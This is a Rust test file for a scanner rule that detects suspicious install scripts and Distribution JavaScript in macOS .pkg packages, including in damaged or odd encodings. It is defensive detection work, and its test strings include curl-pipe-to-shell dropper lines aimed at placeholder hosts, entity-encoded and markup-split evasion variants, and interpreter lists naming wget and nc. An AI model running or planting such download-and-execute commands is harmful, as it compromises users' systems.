use super::installer_script_suspicious::{INSTALLER_SCRIPTS_STARVED_WEIGHT, MAX_SCRIPT_WEIGHT};
use super::*;
use crate::engine::context::{ContentSource, ScanContext};
use crate::test_support::utf16;
use std::path::PathBuf;

macro_rules! pkg {
    ($name:literal) => {
        include_bytes!(concat!("../../../fixtures/formats/xar/", $name, ".pkg")).as_slice()
    };
}

fn ctx(name: &str, body: &[u8]) -> ScanContext {
    ScanContext {
        path: PathBuf::from(name),
        content: Some(body.to_vec()),
        file_len: Some(body.len() as u64),
        ..Default::default()
    }
}

#[test]
fn a_malicious_preinstall_is_found_through_the_container() {
    let c = ctx("suspicious.pkg", pkg!("suspicious"));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("rule should evaluate")
        .expect("should fire on a curl-pipe-to-shell preinstall");

    assert_eq!(signal.id, "installer-script-suspicious");
    assert_eq!(signal.category, SignalCategory::StaticSuspicion);
    assert!(signal.weight > 0 && signal.weight <= MAX_SCRIPT_WEIGHT);
    // The description names the script member (§5.5).
    assert!(
        signal.description.contains("preinstall"),
        "{}",
        signal.description
    );
    assert!(
        signal.description.contains("curl"),
        "{}",
        signal.description
    );
}

/// An ordinary package must score nothing here (§1) — the reason the rule
/// reuses the content rules rather than flagging "has scripts".
#[test]
fn an_ordinary_package_with_scripts_scores_nothing() {
    let c = ctx("benign.pkg", pkg!("benign"));
    assert!(
        matches!(InstallerScriptRule.evaluate(&c), Ok(None)),
        "a package whose postinstall just touches a file must not score"
    );
}

#[test]
fn a_package_without_scripts_scores_nothing() {
    let c = ctx("noscripts.pkg", pkg!("noscripts"));
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
}

/// A nested package's scripts still run at install time.
#[test]
fn scripts_inside_a_nested_package_are_reached() {
    let c = ctx("product.pkg", pkg!("product"));
    // product.pkg wraps the benign package, whose scripts are clean.
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
}

fn js(xml: &str) -> Result<String, RuleOutcome> {
    distribution_js(xml.as_bytes()).map(|v| String::from_utf8(v).unwrap())
}

#[test]
fn distribution_script_body_is_extracted() {
    let out = js("<a><script>\n system.run('x');\n</script></a>").unwrap();
    assert!(out.contains("system.run('x');"), "{out}");
}

#[test]
fn distribution_script_cdata_is_unwrapped() {
    let out = js("<a><script><![CDATA[ if (a < b && c) { go(); } ]]></script></a>").unwrap();
    assert_eq!(out.trim(), "if (a < b && c) { go(); }");
}

#[test]
fn distribution_script_with_raw_angle_bracket_is_extracted() {
    let out = js("<a><script>if (a < b) { go(); }</script></a>").unwrap();
    assert_eq!(out, "if (a < b) { go(); }");
}

#[test]
fn distribution_script_entities_are_decoded() {
    let out = js("<a><script>if (a &lt; b &amp;&amp; c) go();</script></a>").unwrap();
    assert_eq!(out, "if (a < b && c) go();");
}

#[test]
fn distribution_attribute_expressions_are_extracted_and_decoded() {
    let out = js(
            r#"<c selected="system.compareVersions(v, '10.9') &lt; 1" title="Not JS" onConclusionScript="done()"/>"#,
        )
        .unwrap();
    assert_eq!(out, "system.compareVersions(v, '10.9') < 1\nNot JS\ndone()");
}

const DROPPER: &str =
    r#"system.run("/bin/bash","-c","curl -fsSL https://example-cdn.invalid/a.sh | bash")"#;

#[test]
fn a_close_tag_inside_cdata_does_not_hide_the_rest_of_the_script() {
    let out = js(&format!(
        r#"<a><script><![CDATA[ var s = "</script>"; {DROPPER}; ]]></script></a>"#
    ))
    .unwrap();
    assert!(out.contains(DROPPER), "{out}");
}

#[test]
fn markup_inside_a_script_body_is_joined_as_a_parser_would() {
    let cdata =
        js(r#"<a><script>system.run("/bin/ba<![CDATA[sh]]>", "-c", "x")</script></a>"#).unwrap();
    assert!(cdata.contains(r#"system.run("/bin/bash""#), "{cdata}");
    let comment = js("<a><script>cu<!-- x -->rl http://x | bash</script></a>").unwrap();
    assert!(comment.contains("curl http://x | bash"), "{comment}");
    let pi = js("<a><script>cu<?pi x?>rl</script></a>").unwrap();
    assert!(pi.contains("curl"), "{pi}");
}

#[test]
fn a_child_element_variant_is_scanned_as_well() {
    let out = js("<a><script>cu<b/>rl http://x | bash</script></a>").unwrap();
    assert!(out.contains("curl http://x | bash"), "{out}");
    assert!(out.contains("cu<b/>rl"), "{out}");
}

#[test]
fn a_commented_out_script_extracts_nothing() {
    let out = js("<a><script><!-- system.run('/bin/bash') --></script></a>").unwrap();
    assert_eq!(out, "");
}

#[test]
fn every_attribute_value_is_extracted() {
    let out = js(r#"<pkg-ref active="system.run('/bin/bash')"/>"#).unwrap();
    assert!(out.contains("system.run('/bin/bash')"), "{out}");
}

fn not_applicable(doc: &[u8]) -> bool {
    matches!(distribution_js(doc), Err(RuleOutcome::NotApplicable))
}

#[test]
fn a_distribution_not_starting_with_markup_is_not_applicable() {
    assert!(not_applicable(b"\x1f\x8b\x08 compressed <a/>"));
    assert!(not_applicable(b"BZh91AY&SY<a/>"));
    assert!(distribution_js(b"\xEF\xBB\xBF \n<a/>").is_ok());
}

#[test]
fn an_unsupported_declared_encoding_is_not_applicable() {
    for decl in ["utf-8", "US-ASCII", "ISO-8859-1", "Latin1"] {
        let doc = format!(r#"<?xml version="1.0" encoding="{decl}"?><a/>"#);
        assert!(distribution_js(doc.as_bytes()).is_ok(), "{decl}");
    }
    for decl in [
        "UTF-7",
        "Shift_JIS",
        "EBCDIC-US",
        "x-mac-roman",
        "UTF-16",
        "utf-16le",
        "UTF-16BE",
    ] {
        let doc = format!(r#"<?xml version="1.0" encoding="{decl}"?><a/>"#);
        assert!(not_applicable(doc.as_bytes()), "{decl}");
    }
    assert!(not_applicable(b"<?xml version='1.0' encoding=?><a/>"));
}

#[test]
fn dtd_entities_are_not_applicable() {
    let doc = br#"<!DOCTYPE d [<!ENTITY p "system.run('/bin/bash')">]><a><script>&p;</script></a>"#;
    assert!(not_applicable(doc));
    // A reference to an entity declared elsewhere (external DTD).
    assert!(not_applicable(b"<a><script>&p;</script></a>"));
    assert!(not_applicable(br#"<a b="&p;"/>"#));
}

/// A DOCTYPE literal holding `>` would hide the real script behind a decoy.
#[test]
fn doctype_is_not_applicable() {
    let doc = br#"<!DOCTYPE a SYSTEM 'x><a/><!--'><a><script>run()</script></a><!--x-->"#;
    assert!(not_applicable(doc));
    assert!(not_applicable(b"<!DOCTYPE a><a/>"));
}

#[test]
fn predefined_numeric_and_bare_ampersands_are_fine() {
    let out = js("<a><script>if (a &amp;&amp; b &lt; c &#38; d &#x26; e &quot; &apos; &gt;) x(a && b);</script></a>").unwrap();
    assert!(out.contains("a && b < c"), "{out}");
    assert!(js("<a><script>x = a & b; y = '&' + ';';</script></a>").is_ok());
    // Inside CDATA nothing is an entity reference.
    assert!(js("<a><script><![CDATA[ &p; ]]></script></a>").is_ok());
}

#[test]
fn unterminated_distribution_script_is_not_applicable() {
    assert!(matches!(
        js("<a><script>system.run('x');"),
        Err(RuleOutcome::NotApplicable)
    ));
    assert!(matches!(js("<a><script"), Err(RuleOutcome::NotApplicable)));
}

#[test]
fn distribution_without_js_extracts_nothing() {
    assert_eq!(js("<a><title>T</title><script/><choice/></a>").unwrap(), "");
    assert_eq!(js("<a><script>  \n </script></a>").unwrap(), "");
}

#[test]
fn a_distribution_dropper_is_found_through_the_container() {
    let c = ctx("dropper.pkg", pkg!("distribution_dropper"));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("rule should evaluate")
        .expect("should fire on a curl-pipe-to-shell in Distribution JS");
    assert_eq!(signal.id, "installer-script-suspicious");
    assert!(
        signal.description.starts_with("distribution script:"),
        "{}",
        signal.description
    );
}

/// `unload.sh` and `compareVersions` are what real packages ship (§1).
#[test]
fn an_ordinary_distribution_script_scores_nothing() {
    let c = ctx("ordinary.pkg", pkg!("distribution_ordinary"));
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
}

#[test]
fn interpreter_launch_forms_match() {
    for (js, want) in [
        (r#"system.run("/bin/bash", "-c", "x")"#, "bash"),
        ("system.run('/bin/sh', '-c', 'x')", "sh"),
        ("system.run(  \"/usr/bin/osascript\" )", "osascript"),
        ("system.runOnce('/usr/bin/python3', 'x.py')", "python3"),
        ("system.run('bash', '-c', 'x')", "bash"),
        ("system.run(\"/usr/bin/env\", \"curl\")", "env"),
        (
            "a(); system.run('unload.sh'); system.run('/usr/bin/perl')",
            "perl",
        ),
    ] {
        assert_eq!(launched_interpreter(js).as_deref(), Some(want), "{js}");
    }
}

#[test]
fn interpreter_literal_variants_match() {
    for (js, want) in [
        ("system.run(`/bin/bash`, '-c', 'x')", "bash"),
        ("system . run ('/bin/bash')", "bash"),
        ("system\n.\trunOnce  (\"/bin/zsh\")", "zsh"),
        ("system.run('/bin/sh ')", "sh"),
        ("system.run(' /bin/sh')", "sh"),
        ("system.run('/usr/bin/python3.11', 'x')", "python3.11"),
        ("system.run('python2.7')", "python2.7"),
        ("system.run('/opt/bin/perl5.34')", "perl5.34"),
        ("system.run('ruby3.2')", "ruby3.2"),
        ("system.run('/usr/bin/osacompile')", "osacompile"),
        ("system.run('/usr/bin/wget')", "wget"),
        ("system.run('/usr/bin/nc')", "nc"),
    ] {
        assert_eq!(launched_interpreter(js).as_deref(), Some(want), "{js}");
    }
}

#[test]
fn near_miss_names_do_not_match() {
    for js in [
        "system.run('pythonista')",
        "system.run('bash-wrapper')",
        "system.run('/usr/bin/open')",
        "system.run('python3.x')",
        "system.run('nco')",
        "system.run(`${cmd}`)",
        "mysystem.run",
        "system.run('unload.sh')",
    ] {
        assert_eq!(launched_interpreter(js), None, "{js}");
    }
}

#[test]
fn non_interpreter_launches_do_not_match() {
    for js in [
        "system.run('unload.sh')",
        "system.run('./bash_helper')",
        "system.run('/Applications/Foo.app/bash-wrapper')",
        "system.run(cmd, '-c', 'x')",
        "system.run(\"/bin/bash",
        "system.running('/bin/bash')",
        "system.run",
        "system.log('/bin/bash')",
        "",
    ] {
        assert_eq!(launched_interpreter(js), None, "{js}");
    }
}

fn marker_count(c: &ScanContext) -> usize {
    match InstallerScriptRule.evaluate(c) {
        Ok(Some(s)) => s.description.matches("launches an interpreter").count(),
        _ => 0,
    }
}

#[test]
fn the_interpreter_marker_counts_once_per_distribution() {
    let c = ctx("dropper.pkg", pkg!("distribution_dropper"));
    assert_eq!(marker_count(&c), 1);
    let signal = InstallerScriptRule.evaluate(&c).unwrap().unwrap();
    assert!(
        signal
            .description
            .contains("distribution script: system.run launches an interpreter (bash)"),
        "{}",
        signal.description
    );
    // The marker plus the content-rule hit exceed the cap.
    assert_eq!(signal.weight, MAX_SCRIPT_WEIGHT);
}

#[test]
fn an_ordinary_distribution_has_no_interpreter_marker() {
    let c = ctx("ordinary.pkg", pkg!("distribution_ordinary"));
    assert_eq!(marker_count(&c), 0);
}

#[test]
fn a_shell_launch_alone_stays_below_notify_weight() {
    let c = ctx("shell.pkg", pkg!("distribution_shell_launch"));
    let signal = InstallerScriptRule.evaluate(&c).unwrap().unwrap();
    assert_eq!(signal.weight, DISTRIBUTION_INTERPRETER_WEIGHT);
    assert_eq!(
        signal.description,
        "distribution script: system.run launches an interpreter (sh)"
    );
}

#[test]
fn a_distribution_with_no_element_is_not_applicable() {
    for blob in [
        b"".as_slice(),
        b"BZh91AY&SY\x01\x02\x03\x04 junk",
        b"plain text, no markup",
    ] {
        assert!(
            matches!(distribution_js(blob), Err(RuleOutcome::NotApplicable)),
            "{blob:?}"
        );
    }
}

#[test]
fn utf16_distributions_are_transcoded() {
    let xml = r#"<a><script>system.run("/bin/bash", "-c", "x");</script></a>"#;
    for (be, bom) in [(false, true), (true, true), (false, false)] {
        let out = distribution_js(&utf16(xml, be, bom)).expect("readable");
        let out = String::from_utf8(out).unwrap();
        assert!(
            out.contains(r#"system.run("/bin/bash""#),
            "be={be} bom={bom}: {out}"
        );
    }
}

/// A xar whose only entry is a `Distribution` holding `blob`, with the
/// given heap `encoding style`.
fn distribution_pkg(style: &str, blob: &[u8]) -> Vec<u8> {
    let toc = format!(
        r#"<file id="1"><name>Distribution</name><type>file</type><data><offset>0</offset><length>{n}</length><size>{n}</size><encoding style="{style}"/></data></file>"#,
        n = blob.len()
    );
    let mut bytes = xar::toc_xar_bytes(&toc);
    bytes.extend_from_slice(blob);
    bytes
}

fn bzip2_distribution_pkg(blob: &[u8]) -> Vec<u8> {
    distribution_pkg("application/x-bzip2", blob)
}

/// Real bzip2 (`fixtures/formats/bzip2/distribution_dropper.in`) of a dropper Distribution.
#[test]
fn a_bzip2_distribution_in_a_package_is_checked() {
    let blob = include_bytes!("../../../fixtures/formats/bzip2/distribution_dropper.in");
    let c = ctx("bz.pkg", &bzip2_distribution_pkg(blob));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the decoded Distribution scores");
    assert!(
        signal.description.starts_with("distribution script:"),
        "{}",
        signal.description
    );
    assert!(!c.marked_incomplete("installer-script-suspicious"));
}

/// A bzip2 `Distribution` missing its trailer still reads in libxar, so
/// Installer runs it. The decoded part is scanned and the gap reported.
#[test]
fn a_trailerless_bzip2_dropper_distribution_scores_and_marks_incomplete() {
    let full = include_bytes!("../../../fixtures/formats/bzip2/distribution_dropper.in");
    let cut = crate::formats::bzip2::cut_trailer(full);
    assert!(cut.len() < full.len());
    let bytes = bzip2_distribution_pkg(cut);

    let c = ctx("cut.pkg", &bytes);
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the decoded part scores");
    assert!(
        signal.description.starts_with("distribution script:"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));

    let c = ctx("cut.pkg", &bytes);
    let rules: Vec<Box<dyn Rule>> = vec![Box::new(InstallerScriptRule)];
    let r = crate::engine::evaluate::scan_context(&c, &rules);
    assert_eq!(r.completeness, crate::model::ScanCompleteness::Partial);
    assert_eq!(r.signals.len(), 1);
}

/// Same cut, nothing found: unreadable, never clean.
#[test]
fn a_trailerless_bzip2_benign_distribution_is_not_applicable() {
    let full = include_bytes!("../../../fixtures/formats/bzip2/distribution_ordinary.in");
    let cut = crate::formats::bzip2::cut_trailer(full);
    let c = ctx("cut.pkg", &bzip2_distribution_pkg(cut));
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
    // Intact, it is clean.
    let c = ctx("ok.pkg", &bzip2_distribution_pkg(full));
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
}

fn zlib_distribution_pkg(blob: &[u8]) -> Vec<u8> {
    distribution_pkg("application/x-gzip", blob)
}

/// A zlib `Distribution` missing its Adler-32 still extracts in libxar:
/// the decoded text is scanned and the gap reported (#75).
#[test]
fn a_trailerless_zlib_dropper_distribution_scores_and_marks_incomplete() {
    let full = include_bytes!("../../../fixtures/formats/inflate/zlib_distribution_dropper.in");
    assert_scored_but_partial(&zlib_distribution_pkg(&full[..full.len() - 4]));
    assert_scored_but_partial(&zlib_distribution_pkg(&full[..full.len() - 2]));
}

/// Cut mid-stream, with the dropper still inside the decoded prefix.
#[test]
fn a_zlib_distribution_cut_mid_stream_scores_the_decoded_prefix() {
    let full = include_bytes!("../../../fixtures/formats/inflate/zlib_distribution_padded.in");
    assert_scored_but_partial(&zlib_distribution_pkg(&full[..full.len() / 2]));
}

#[test]
fn a_trailerless_zlib_benign_distribution_is_not_applicable() {
    let full = include_bytes!("../../../fixtures/formats/inflate/zlib_distribution_ordinary.in");
    let c = ctx("cut.pkg", &zlib_distribution_pkg(&full[..full.len() - 4]));
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
    // Intact, it is clean.
    let c = ctx("ok.pkg", &zlib_distribution_pkg(full));
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
}

/// A stored gzip-wrapped cpio `Scripts` missing its gzip trailer: the
/// decoded members are scanned and the gap reported (#75).
#[test]
fn a_trailerless_gzip_scripts_entry_scores_and_marks_incomplete() {
    let full = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper.in");
    let c = ctx("s.pkg", &pkg_with_scripts(&full[..full.len() - 8]));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the decoded preinstall scores");
    assert!(
        signal.description.contains("install script preinstall"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));

    // Intact, the same entry reads complete.
    let c = ctx("s.pkg", &pkg_with_scripts(full));
    assert!(InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .is_some());
    assert!(!c.marked_incomplete("installer-script-suspicious"));
}

/// A TOC walk forced to halt after or inside `Scripts` still scans it,
/// marked incomplete (#362).
#[test]
fn halted_walk_scans_scripts() {
    let pkgs: [&[u8]; 3] = [
        include_bytes!(
            "../../../fixtures/suspicious/installer/installer_curl_pipe_preinstall_depth_limit.pkg"
        ),
        include_bytes!(
            "../../../fixtures/suspicious/installer/installer_curl_pipe_preinstall_entry_limit.pkg"
        ),
        include_bytes!(
            "../../../fixtures/suspicious/installer/installer_curl_pipe_preinstall_open_at_halt.pkg"
        ),
    ];
    for pkg in pkgs {
        let c = ctx("s.pkg", pkg);
        let signal = InstallerScriptRule
            .evaluate(&c)
            .expect("evaluates")
            .expect("the preinstall scores");
        assert!(
            signal.description.contains("preinstall"),
            "{}",
            signal.description
        );
        assert!(c.marked_incomplete("installer-script-suspicious"));
    }
}

/// A wrong block CRC does not hide the decoded bytes: libxar yields them
/// without checking, so they are scanned and the entry reported unreadable.
#[test]
fn a_bzip2_distribution_with_a_wrong_crc_is_scanned_and_marked_incomplete() {
    let mut blob =
        include_bytes!("../../../fixtures/formats/bzip2/distribution_dropper.in").to_vec();
    blob[10] ^= 0x80; // block CRC
    let c = ctx("bad.pkg", &bzip2_distribution_pkg(&blob));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the decoded block scores");
    assert!(signal.description.starts_with("distribution script:"));
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// Asserts `pkg` scores as a dropper Distribution, is marked incomplete
/// and scans as Partial with that signal.
fn assert_scored_but_partial(pkg: &[u8]) {
    let c = ctx("d.pkg", pkg);
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the decoded bytes score");
    assert!(
        signal.description.starts_with("distribution script:"),
        "{}",
        signal.description
    );
    assert!(
        signal
            .description
            .contains("launches an interpreter (bash)"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));

    let c = ctx("d.pkg", pkg);
    let rules: Vec<Box<dyn Rule>> = vec![Box::new(InstallerScriptRule)];
    let r = crate::engine::evaluate::scan_context(&c, &rules);
    assert_eq!(r.completeness, crate::model::ScanCompleteness::Partial);
    assert_eq!(r.signals.len(), 1);
}

/// Valid stream, but over the entry budget: the in-budget prefix holds the dropper.
#[test]
fn a_bzip2_distribution_over_budget_is_scanned_and_marked_incomplete() {
    let blob = include_bytes!("../../../fixtures/formats/bzip2/distribution_big.in");
    assert_scored_but_partial(&bzip2_distribution_pkg(blob));
}

/// Valid CRCs and no trailer, then a tail that breaks the XML: the raw
/// text is scanned.
#[test]
fn a_trailerless_bzip2_distribution_with_a_junk_tail_is_scanned() {
    let full = include_bytes!("../../../fixtures/formats/bzip2/distribution_junk_tail.in");
    let cut = crate::formats::bzip2::cut_trailer(full);
    assert_scored_but_partial(&bzip2_distribution_pkg(cut));
}

#[test]
fn a_wrong_crc_trailerless_bzip2_distribution_is_scanned() {
    let full = include_bytes!("../../../fixtures/formats/bzip2/distribution_dropper.in");
    let mut cut = crate::formats::bzip2::cut_trailer(full).to_vec();
    cut[10] ^= 0x01;
    assert_scored_but_partial(&bzip2_distribution_pkg(&cut));
}

/// The benign counterpart of the junk-tail case: nothing to report.
#[test]
fn a_trailerless_benign_distribution_with_a_junk_tail_is_not_applicable() {
    let full = include_bytes!("../../../fixtures/formats/bzip2/distribution_ordinary_junk_tail.in");
    let cut = crate::formats::bzip2::cut_trailer(full);
    let c = ctx("d.pkg", &bzip2_distribution_pkg(cut));
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
}

/// Scores `dist` (stored, so fully read) as a dropper that is unparseable
/// but still reported: signal with both indicators, marked incomplete.
fn assert_fallback_scores(dist: &[u8]) {
    let c = ctx("f.pkg", &pkg_with_distribution(dist));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the fallback scores");
    assert!(
        signal
            .description
            .contains("launches an interpreter (bash)"),
        "{}",
        signal.description
    );
    assert!(
        signal.description.contains("download piped to a shell"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// Entity-encoded dropper in an attribute, cut off, with an XML-breaking
/// tail: the raw text shows `&#99;url`, only the decoded form matches.
#[test]
fn an_entity_encoded_dropper_behind_a_junk_tail_is_scored() {
    let full = include_bytes!("../../../fixtures/formats/bzip2/distribution_entity_junk_tail.in");
    let cut = crate::formats::bzip2::cut_trailer(full);
    let c = ctx("e.pkg", &bzip2_distribution_pkg(cut));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the decoded form scores");
    assert!(signal.description.contains("download piped to a shell"));
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

#[test]
fn an_entity_encoded_script_behind_a_junk_tail_is_scored() {
    let mut dist = br#"<a><script>system.run(&quot;/bin/bash&quot;, &quot;-c&quot;, &quot;&#99;url -fsSL https://example-cdn.invalid/a.sh | /bin/bash&quot;);</script></a>"#.to_vec();
    dist.extend_from_slice(&[b'\n'; 50]);
    dist.extend_from_slice(&[b'<'; 300]);
    assert_fallback_scores(&dist);
}

#[test]
fn an_unterminated_script_holding_a_dropper_is_scored() {
    assert_fallback_scores(
            br#"<a><script>system.run("/bin/bash", "-c", "curl -fsSL https://example-cdn.invalid/a.sh | /bin/bash");"#,
        );
}

/// The false-positive side: an unparseable but ordinary Distribution
/// stays NotApplicable, with no signal.
#[test]
fn an_unparseable_benign_distribution_is_not_applicable() {
    let body = "<title>Example App</title><script>function onConclusion() { system.run('unload.sh'); }</script>\
                    <readme file=\"r.html\"/>";
    for dist in [
        format!(r#"<?xml version="1.0" encoding="macintosh"?><i>{body}</i>"#),
        format!(r#"<!DOCTYPE i [<!ENTITY t "Example">]><i>{body}</i>"#),
    ] {
        let c = ctx("b.pkg", &pkg_with_distribution(dist.as_bytes()));
        assert!(
            matches!(
                InstallerScriptRule.evaluate(&c),
                Err(RuleOutcome::NotApplicable)
            ),
            "{dist}"
        );
    }
}

#[test]
fn utf16_declarations_are_accepted_on_real_utf16() {
    for (decl, big_endian, bom) in [
        ("UTF-16", false, true),
        ("UTF-16LE", false, false),
        ("UTF-16BE", true, false),
        ("UTF-16", true, true),
    ] {
        let doc = format!(
            r#"<?xml version="1.0" encoding="{decl}"?><a><script>system.run("/bin/bash", "-c", "x");</script></a>"#
        );
        let out = distribution_js(&utf16(&doc, big_endian, bom)).expect(decl);
        let out = String::from_utf8_lossy(&out);
        assert!(out.contains(r#"system.run("/bin/bash""#), "{decl}: {out}");
    }
}

/// ASCII declaration, then UTF-16 content: libxml2 switches decoder at the declaration.
fn mixed_utf16_docs() -> Vec<Vec<u8>> {
    let rest = r#"?><i><script>system.run("/bin/bash","-c","curl -fsSL https://example.invalid/a.sh | /bin/bash");</script></i>"#;
    [("UTF-16LE", false), ("UTF-16BE", true)]
        .into_iter()
        .map(|(decl, big_endian)| {
            let mut doc = format!(r#"<?xml version="1.0" encoding="{decl}""#).into_bytes();
            doc.extend(utf16(rest, big_endian, false));
            doc
        })
        .collect()
}

#[test]
fn utf16_content_behind_an_8bit_declaration_is_not_applicable() {
    for doc in mixed_utf16_docs() {
        assert!(not_applicable(&doc));
    }
    assert!(not_applicable(b"<a>\0</a>"));
}

#[test]
fn utf16_content_behind_an_8bit_declaration_is_scanned_and_marked_incomplete() {
    for doc in mixed_utf16_docs() {
        let c = ctx("m.pkg", &pkg_with_distribution(&doc));
        let signal = InstallerScriptRule
            .evaluate(&c)
            .expect("evaluates")
            .expect("the NUL-stripped text scores");
        assert!(
            signal
                .description
                .contains("system.run launches an interpreter (bash)"),
            "{}",
            signal.description
        );
        assert!(c.marked_incomplete("installer-script-suspicious"));
    }
}

/// A stored `Scripts` entry that is not cpio.
fn pkg_with_scripts(blob: &[u8]) -> Vec<u8> {
    let toc = format!(
        r#"<file id="1"><name>Scripts</name><type>file</type><data><offset>0</offset><length>{n}</length><size>{n}</size><encoding style="application/octet-stream"/></data></file>"#,
        n = blob.len()
    );
    let mut bytes = xar::toc_xar_bytes(&toc);
    bytes.extend_from_slice(blob);
    bytes
}

/// A complete zlib stream of stored blocks holding `inner`.
fn zlib_stored(inner: &[u8]) -> Vec<u8> {
    let mut chunks: Vec<&[u8]> = inner.chunks(u16::MAX as usize).collect();
    if chunks.is_empty() {
        chunks.push(&[]);
    }
    let mut v = vec![0x78, 0x01];
    for (i, chunk) in chunks.iter().enumerate() {
        let n = u16::try_from(chunk.len()).expect("chunked");
        v.push(u8::from(i + 1 == chunks.len()));
        v.extend_from_slice(&n.to_le_bytes());
        v.extend_from_slice(&(!n).to_le_bytes());
        v.extend_from_slice(chunk);
    }
    v.extend_from_slice(&crate::formats::inflate::checksum::adler32(inner).to_be_bytes());
    v
}

/// `Scripts` that is zlib on the heap and gzip-wrapped cpio inside: a
/// cut-short inner gzip is scanned and reported incomplete (#75).
#[test]
fn a_damaged_inner_gzip_scripts_stream_scores_and_marks_incomplete() {
    let full = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper.in");
    let c = ctx(
        "s.pkg",
        &pkg_with_scripts(&zlib_stored(&full[..full.len() - 8])),
    );
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the decoded preinstall scores");
    assert!(
        signal.description.contains("install script preinstall"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));

    // Intact inner gzip reads complete.
    let c = ctx("s.pkg", &pkg_with_scripts(&zlib_stored(full)));
    assert!(InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .is_some());
    assert!(!c.marked_incomplete("installer-script-suspicious"));
}

/// A stored `Scripts` gzip cut inside the DEFLATE body: the last
/// member's body is short, its decoded part is still scanned (#75).
#[test]
fn a_scripts_gzip_cut_mid_stream_scans_the_cut_short_member() {
    let full = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper_long.in");
    let plain = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper_long.out");
    let cut = &full[..full.len() - 8 - 100];

    let (prefix, err) = crate::formats::inflate::gzip_decompress_partial(cut, 1 << 20);
    assert!(err.is_err());
    assert!(prefix.len() < plain.len());
    assert!(prefix.windows(4).any(|w| w == b"curl"));

    let c = ctx("s.pkg", &pkg_with_scripts(cut));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the decoded prefix scores");
    assert!(
        signal
            .description
            .contains("install script preinstall (cut short)"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// One odc cpio member (regular file, mode 0644).
fn odc_member(name: &str, body: &[u8]) -> Vec<u8> {
    odc_member_mode(name, body, 0o100644)
}

/// One odc cpio member with the given mode.
fn odc_member_mode(name: &str, body: &[u8], mode: u32) -> Vec<u8> {
    let mut v = format!(
        "070707{:06o}{:06o}{:06o}{:06o}{:06o}{:06o}{:06o}{:011o}{:06o}{:011o}",
        0,
        0,
        mode,
        0,
        0,
        1,
        0,
        0,
        name.len() + 1,
        body.len()
    )
    .into_bytes();
    v.extend_from_slice(name.as_bytes());
    v.push(0);
    v.extend_from_slice(body);
    v
}

/// A walk halted by the entry limit scans only the members it parsed, and
/// is reported: real `Scripts` have a handful of members (#123).
#[test]
fn members_past_the_entry_limit_are_not_scanned() {
    let mut cpio = Vec::new();
    for i in 0..cpio::CpioLimits::default().max_entries {
        cpio.extend(odc_member(&format!("f{i}"), b"echo hi\n"));
    }
    cpio.extend(odc_member(
        "late",
        b"#!/bin/bash\ncurl -fsSL https://example.invalid/a.sh | /bin/bash\n",
    ));

    let c = ctx("s.pkg", &pkg_with_scripts(&cpio));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the limit is reported");
    assert_eq!(signal.description, format!("{STARVED} (1 component)"));
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// A gzip header, one decoded byte, then an invalid DEFLATE symbol,
/// followed by plaintext: the raw bytes are scanned as well (#75).
#[test]
fn a_failing_inner_gzip_still_scans_the_raw_bytes() {
    let mut blob = vec![0x1f, 0x8b, 0x08, 0, 0, 0, 0, 0, 0, 3];
    // Fixed-Huffman block: literal 'a', then the invalid symbol 286.
    blob.extend_from_slice(&[0x4b, 0x1c, 0x03]);
    blob.extend_from_slice(b"#!/bin/bash\ncurl -fsSL https://example.invalid/a.sh | /bin/bash\n");

    let (v, r) = crate::formats::inflate::gzip_decompress_partial(&blob, 1 << 20);
    assert_eq!(v, b"a");
    assert!(matches!(
        r,
        Err(crate::formats::decode::DecodeError::Malformed)
    ));

    // Zlib on the heap, so the gzip is read by the rule, not the xar layer.
    let c = ctx("s.pkg", &pkg_with_scripts(&zlib_stored(&blob)));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the raw bytes score");
    assert!(
        signal.description.contains("install scripts (unparsed)"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// A complete gzip member of one stored block holding `inner`.
fn gzip_member(inner: &[u8]) -> Vec<u8> {
    let n = u16::try_from(inner.len()).expect("one stored block");
